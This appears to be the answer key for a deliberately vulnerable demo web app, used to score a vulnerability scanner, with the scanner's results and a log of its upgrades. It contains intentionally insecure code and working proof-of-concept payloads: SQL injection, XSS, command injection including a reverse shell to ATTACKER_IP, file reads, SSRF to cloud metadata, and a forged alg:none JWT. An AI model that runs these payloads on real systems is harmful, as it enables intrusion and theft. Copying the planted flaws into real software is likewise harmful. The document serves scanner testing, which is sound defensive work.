# SecureVault — Ground Truth Vulnerability Map

This is the complete list of **intentional vulnerabilities** planted in the demo app.
Use this to score V-8 Scanner results: every finding should map to one of these,
and every vuln here should be detected.

---

## Scoring Summary

| # | Vuln Type | Endpoint | Severity | Scanner Should Detect |
|---|-----------|----------|----------|-----------------------|
| 1 | SQL Injection | `POST /login` | Critical | sqli |
| 2 | SQL Injection | `GET /api/users?id=` | Critical | sqli |
| 3 | Reflected XSS | `GET /search?q=` | High | xss |
| 4 | Command Injection (RCE) | `GET /api/ping?host=` | Critical | rce |
| 5 | Path Traversal (LFI) | `GET /download?file=` | High | lfi |
| 6 | SSRF | `GET /api/fetch?url=` | High | ssrf |
| 7 | IDOR | `GET /api/profile/<id>` | High | idor |
| 8 | JWT alg:none | Cookie `token` | Critical | jwt |
| 9 | JWT weak secret | Cookie `token` | High | jwt |
| 10 | Broken Access Control | `GET /admin` | High | bac |
| 11 | CSRF (settings) | `POST /settings` | Medium | csrf |
| 12 | CSRF (register) | `POST /register` | Medium | csrf |
| 13 | CSRF (login) | `POST /login` | Low | csrf |
| 14 | Open Redirect | `GET /redirect?url=` | Medium | open_redirect |
| 15 | Info Disclosure | `GET /api/debug` | High | — (manual) |
| 16 | Plaintext Passwords | DB storage | Medium | — (manual) |
| 17 | Missing Security Headers | All responses | Low | fingerprinter |

**Total: 17 vulnerabilities (13 scanner-detectable)**

---

## Detailed Breakdown

### 1. SQL Injection — Login (`POST /login`)

**File:** `app.py` line 74
```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
cursor.execute(query)
```

**Proof:**
```bash
curl -X POST http://localhost:5002/login \
  -d "username=admin' OR '1'='1&password=anything"
```
Bypasses authentication. The `username` and `password` fields are directly interpolated into the SQL query with no parameterization.

**Impact:** Full authentication bypass. Attacker can log in as any user (including admin) without knowing the password.

---

### 2. SQL Injection — API Users (`GET /api/users?id=`)

**File:** `app.py` line 226
```python
query = f"SELECT id, username, email, role FROM users WHERE id = {user_id}"
cursor.execute(query)
```

**Proof:**
```bash
# Error-based: triggers SQLite error message
curl "http://localhost:5002/api/users?id=1'"

# UNION extraction: dump all users
curl "http://localhost:5002/api/users?id=0 UNION SELECT id,username,password,email FROM users--"

# Boolean-based blind
curl "http://localhost:5002/api/users?id=1 AND 1=1"
curl "http://localhost:5002/api/users?id=1 AND 1=2"
```

**Impact:** Read entire database. Extract usernames, passwords (stored in plaintext), emails, API keys, credit cards, SSNs.

---

### 3. Reflected XSS — Search (`GET /search?q=`)

**File:** `templates/search.html` line 18, 31
```html
<h3>Results for: {{ query | safe }}</h3>
<p class="no-results">No users found matching "{{ query | safe }}"</p>
```
The `| safe` filter tells Jinja2 to NOT escape the output.

**Proof:**
```bash
# Open in browser:
http://localhost:5002/search?q=<script>alert(document.cookie)</script>

# Or via curl to verify reflection:
curl "http://localhost:5002/search?q=<img+src=x+onerror=alert(1)>"
```

**Impact:** Steal session cookies (JWT token), redirect users, deface page, execute actions as victim.

---

### 4. Remote Code Execution — Ping (`GET /api/ping?host=`)

**File:** `app.py` line 291-293
```python
result = subprocess.run(
    f"ping -c 1 {host}",
    shell=True, capture_output=True, text=True, timeout=5
)
```

**Proof:**
```bash
# Read /etc/passwd
curl "http://localhost:5002/api/ping?host=;cat+/etc/passwd"

# Command chaining
curl "http://localhost:5002/api/ping?host=127.0.0.1;id;whoami"

# Reverse shell (attacker machine)
curl "http://localhost:5002/api/ping?host=;bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261"
```

**Impact:** CRITICAL — Full server compromise. Execute any OS command.

---

### 5. Path Traversal / LFI — Download (`GET /download?file=`)

**File:** `app.py` line 315-325
```python
filepath = os.path.join('uploads', filename)
try:
    return send_file(filepath)
except:
    try:
        with open(filename, 'r') as f:  # FALLBACK: reads ANY file
            return f.read()
```

**Proof:**
```bash
# Read /etc/passwd via fallback path (no path joining)
curl "http://localhost:5002/download?file=/etc/passwd"

# Read application source code
curl "http://localhost:5002/download?file=app.py"

# Read config with secrets
curl "http://localhost:5002/download?file=config.py"

# Path traversal through uploads/ prefix
curl "http://localhost:5002/download?file=../app.py"
```

**Impact:** Read any file on the server: source code, credentials, private keys, /etc/shadow (if readable).

---

### 6. SSRF — Fetch URL (`GET /api/fetch?url=`)

**File:** `app.py` line 271
```python
response = requests.get(url, timeout=5)
```

**Proof:**
```bash
# Access internal localhost services
curl "http://localhost:5002/api/fetch?url=http://127.0.0.1:5002/api/debug"

# Cloud metadata (on AWS/GCP)
curl "http://localhost:5002/api/fetch?url=http://169.254.169.254/latest/meta-data/"

# Port scanning
curl "http://localhost:5002/api/fetch?url=http://127.0.0.1:22"

# File protocol (if requests supports it)
curl "http://localhost:5002/api/fetch?url=file:///etc/passwd"
```

**Impact:** Access internal services, read cloud credentials, scan internal network, bypass firewalls.

---

### 7. IDOR — User Profile (`GET /api/profile/<id>`)

**File:** `app.py` line 241-259
```python
@login_required
def api_profile(user_id):
    # NO CHECK if current user owns this profile
    cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
    return jsonify({
        "api_key": user['api_key'],      # LEAKED
        "credit_card": user['credit_card'], # LEAKED
        "ssn": user['ssn']                 # LEAKED
    })
```

**Proof:**
```bash
# Login as any user first, get JWT token, then:
curl http://localhost:5002/api/profile/1 -b "token=YOUR_JWT"
curl http://localhost:5002/api/profile/2 -b "token=YOUR_JWT"
curl http://localhost:5002/api/profile/3 -b "token=YOUR_JWT"
# Each returns different user's sensitive data (SSN, credit card, API key)
```

**Impact:** Any authenticated user can access any other user's profile including SSN, credit card, and API keys by iterating IDs.

---

### 8. JWT Algorithm None — Token Validation

**File:** `app.py` line 37
```python
payload = jwt.decode(token, config.SECRET_KEY, algorithms=["HS256", "none"])
```

**Proof:**
```python
# Forge an admin token with alg:none
import jwt
token = jwt.encode({"user_id": 1, "username": "admin", "role": "admin"}, 
                   key="", algorithm="none")
# Send: Cookie: token=<forged_token>
```
```bash
# Use the forged token:
curl http://localhost:5002/admin -b "token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0."
```

**Impact:** Forge authentication tokens for any user including admin. No key needed.

---

### 9. JWT Weak Secret — Token Signing

**File:** `config.py` line 4
```python
SECRET_KEY = "supersecretkey123"
```

**Proof:**
```bash
# Brute-force the secret with hashcat or jwt-cracker
# Secret is "supersecretkey123" — trivially guessable
python -c "import jwt; print(jwt.decode(TOKEN, 'supersecretkey123', algorithms=['HS256']))"
```

**Impact:** If the attacker brute-forces the secret (it's a common weak password), they can forge any JWT.

---

### 10. Broken Access Control — Admin Panel (`GET /admin`)

**File:** `app.py` line 178-183
```python
@login_required
def admin():
    # VULNERABLE: Only checks if user exists, not if they are admin
    # Missing: if user['role'] != 'admin': return "Access denied", 403
    cursor.execute("SELECT id, username, email, role FROM users")
```

**Proof:**
```bash
# Login as regular user (john_doe / password), then access admin panel:
curl http://localhost:5002/admin -b "token=REGULAR_USER_JWT"
# Returns full user list — no role check
```

**Impact:** Any authenticated user can access the admin panel and view all user accounts.

---

### 11. CSRF — Settings (`POST /settings`)

**File:** `app.py` line 200-208
```python
if request.method == 'POST':
    new_email = request.form.get('email', '')
    # NO CSRF token validation
    cursor.execute("UPDATE users SET email = ? WHERE id = ?", (new_email, user['user_id']))
```

**Proof:**
```html
<!-- Save as csrf_poc.html, open in victim's browser while logged in -->
<form action="http://localhost:5002/settings" method="POST" id="f">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.getElementById('f').submit()</script>
```

**Impact:** Change any logged-in user's email address without their knowledge.

---

### 12. CSRF — Registration (`POST /register`)

**File:** `app.py` line 106-135 — No CSRF token on the registration form.

**Impact:** Low — attacker can create accounts on behalf of victims, but limited direct harm.

---

### 13. CSRF — Login (`POST /login`)

No CSRF token. Enables login CSRF (force victim to authenticate as attacker's account).

**Impact:** Low — session fixation variant.

---

### 14. Open Redirect (`GET /redirect?url=`)

**File:** `app.py` line 331
```python
url = request.args.get('url', '/')
return redirect(url)  # NO validation
```

**Proof:**
```bash
curl -v "http://localhost:5002/redirect?url=https://evil.com"
# Response: 302 Location: https://evil.com
```

**Impact:** Phishing via trusted domain. Can steal OAuth tokens in auth flows.

---

### 15. Information Disclosure — Debug Endpoint (`GET /api/debug`)

**File:** `app.py` line 362-370
```python
return jsonify({
    "secret_key": config.SECRET_KEY[:10] + "...",  # LEAKED
    "database": config.DATABASE,
    "environment": dict(os.environ)  # ENTIRE ENV LEAKED
})
```

**Proof:**
```bash
curl http://localhost:5002/api/debug
# Returns: secret key prefix, database path, ALL environment variables
```

**Impact:** Leaks JWT signing secret (enables #8/#9), database location, and all environment variables.

---

### 16. Plaintext Password Storage

**File:** `database.py` line 53-57 — Passwords stored as plaintext.
```python
('admin', 'admin123', ...),
('john_doe', 'password', ...),
```

**Impact:** Combined with SQLi (#1, #2), attacker gets all passwords in cleartext.

---

### 17. Missing Security Headers

All responses lack:
- `Content-Security-Policy`
- `X-Content-Type-Options`
- `X-Frame-Options`
- `Strict-Transport-Security`
- `Referrer-Policy`
- `Permissions-Policy`

**Impact:** Enables clickjacking, MIME sniffing, no XSS mitigation layer.

---

## V-8 Scanner Scorecard — Scan Results (2026-02-12)

| # | Vulnerability | Scanner | Detected? | Findings | Notes |
|---|--------------|---------|:---------:|:--------:|-------|
| 1 | SQLi — `POST /login` | sqli | **YES** | 2 | POST form params `username` + `password` |
| 2 | SQLi — `GET /api/users?id=` | sqli | **YES** | 15 | Error-based, boolean-blind, time-blind |
| 3 | XSS — `/search?q=` | xss | **YES** | 26 | script, event handlers, SVG, polyglot |
| 4 | RCE — `/api/ping?host=` | rce | **YES** | 1 | Output-based (`id` command output detected) |
| 5 | LFI — `/download?file=` | lfi | **YES** | 1 | Path traversal confirmed |
| 6 | SSRF — `/api/fetch?url=` | ssrf | **YES** | 3 | Internal URL follow confirmed |
| 7 | IDOR — `/api/profile/<id>` | idor | **YES** | 4 | Path parameter differential analysis |
| 8 | JWT alg:none | jwt | **NO** | 0 | Scanner failed to extract JWT token |
| 9 | JWT weak secret | jwt | **NO** | 0 | Scanner failed to extract JWT token |
| 10 | BAC — `/admin` | bac | **NO** | 0 | BAC scanner disabled (needs config) |
| 11 | CSRF — `/settings` | csrf | **YES** | 1 | Missing CSRF token |
| 12 | CSRF — `/register` | csrf | **YES** | 1 | Missing CSRF token |
| 13 | CSRF — `/login` | csrf | **YES** | 1 | Missing CSRF token |
| 14 | Open Redirect — `/redirect` | open_redirect | **YES** | 4 | Multiple redirect params tested |
| 15 | Info Disclosure — `/api/debug` | info_disclosure | **YES** | 1 | ENV vars, secret keys, debug mode exposed |
| 16 | Plaintext Passwords | — | N/A | — | Not scanner-detectable |
| 17 | Missing Headers | fingerprinter | **YES** | 1 | Security headers analysis |

### Detection Rate: **13/16 (81%)** — 13 of 14 scanner-enabled vulns detected

**Missed (3):**
- JWT alg:none — JWT scanner couldn't extract cookie-based token (needs fix)
- JWT weak secret — same root cause as above
- BAC /admin — scanner module disabled by default (requires `roles_profile.json`)

**False Positives / Noise:**
- 38× SQLi on `/api/ping` — RCE endpoint returns shell errors that look like SQL errors
- 6× IDOR on `/redirect` — redirect response differences misinterpreted as IDOR

---

## HTML Report Features (v2)

- **Sorted by severity**: Critical → High → Medium → Low → Info
- **Groupable by type**: Click "Enable Grouping" to collapse findings into type groups
- **Filterable**: Click any type badge to show only that type
- **Collapsible evidence/PoC**: Details sections for cleaner browsing
- **133 total findings** across 12 vulnerability categories

---

## V-8 Scanner Upgrades (v2 — "Super Sec Engineer" Edition)

### Before (v1): 23% detection rate (3/13)
- Only found 4 URLs (crawler was blind)
- Only tested GET query params
- Open Redirect scanner was never loaded
- No info disclosure scanner existed
- JWT scanner never checked cookies
- IDOR only sprayed random params on query strings

### After (v2): 81% detection rate (13/16)
**Discovery Engine** (4-phase reconnaissance):
1. Recursive spider (all links + forms + JS paths)
2. Path brute-force (100+ common endpoints)
3. Smart parameter probing (auto-adds `?id=1`, `?host=localhost`, etc.)
4. Path parameter discovery (IDOR: `/api/profile/1`, `/2`, `/3`)
5. Auto-authentication (tries common creds on login forms)

**Scanner Upgrades:**
- SQLi: POST form testing (catches login form injection)
- RCE: Output-based detection (not just time-based blind)
- JWT: Cookie extraction + auto-login + forged cookie testing
- IDOR: Path parameter differential analysis
- Open Redirect: Now actually loaded (was missing from config)
- Info Disclosure: NEW scanner for debug endpoints, env leaks

**Endpoint Coverage: 40 URLs discovered (was 4) — 14/14 ground truth endpoints reachable**

### Still TODO for 100%:
- Fix JWT scanner token extraction from `Set-Cookie` responses
- Enable BAC scanner with proper role configuration
- Reduce SQLi false positives on RCE endpoints (check for command injection first)
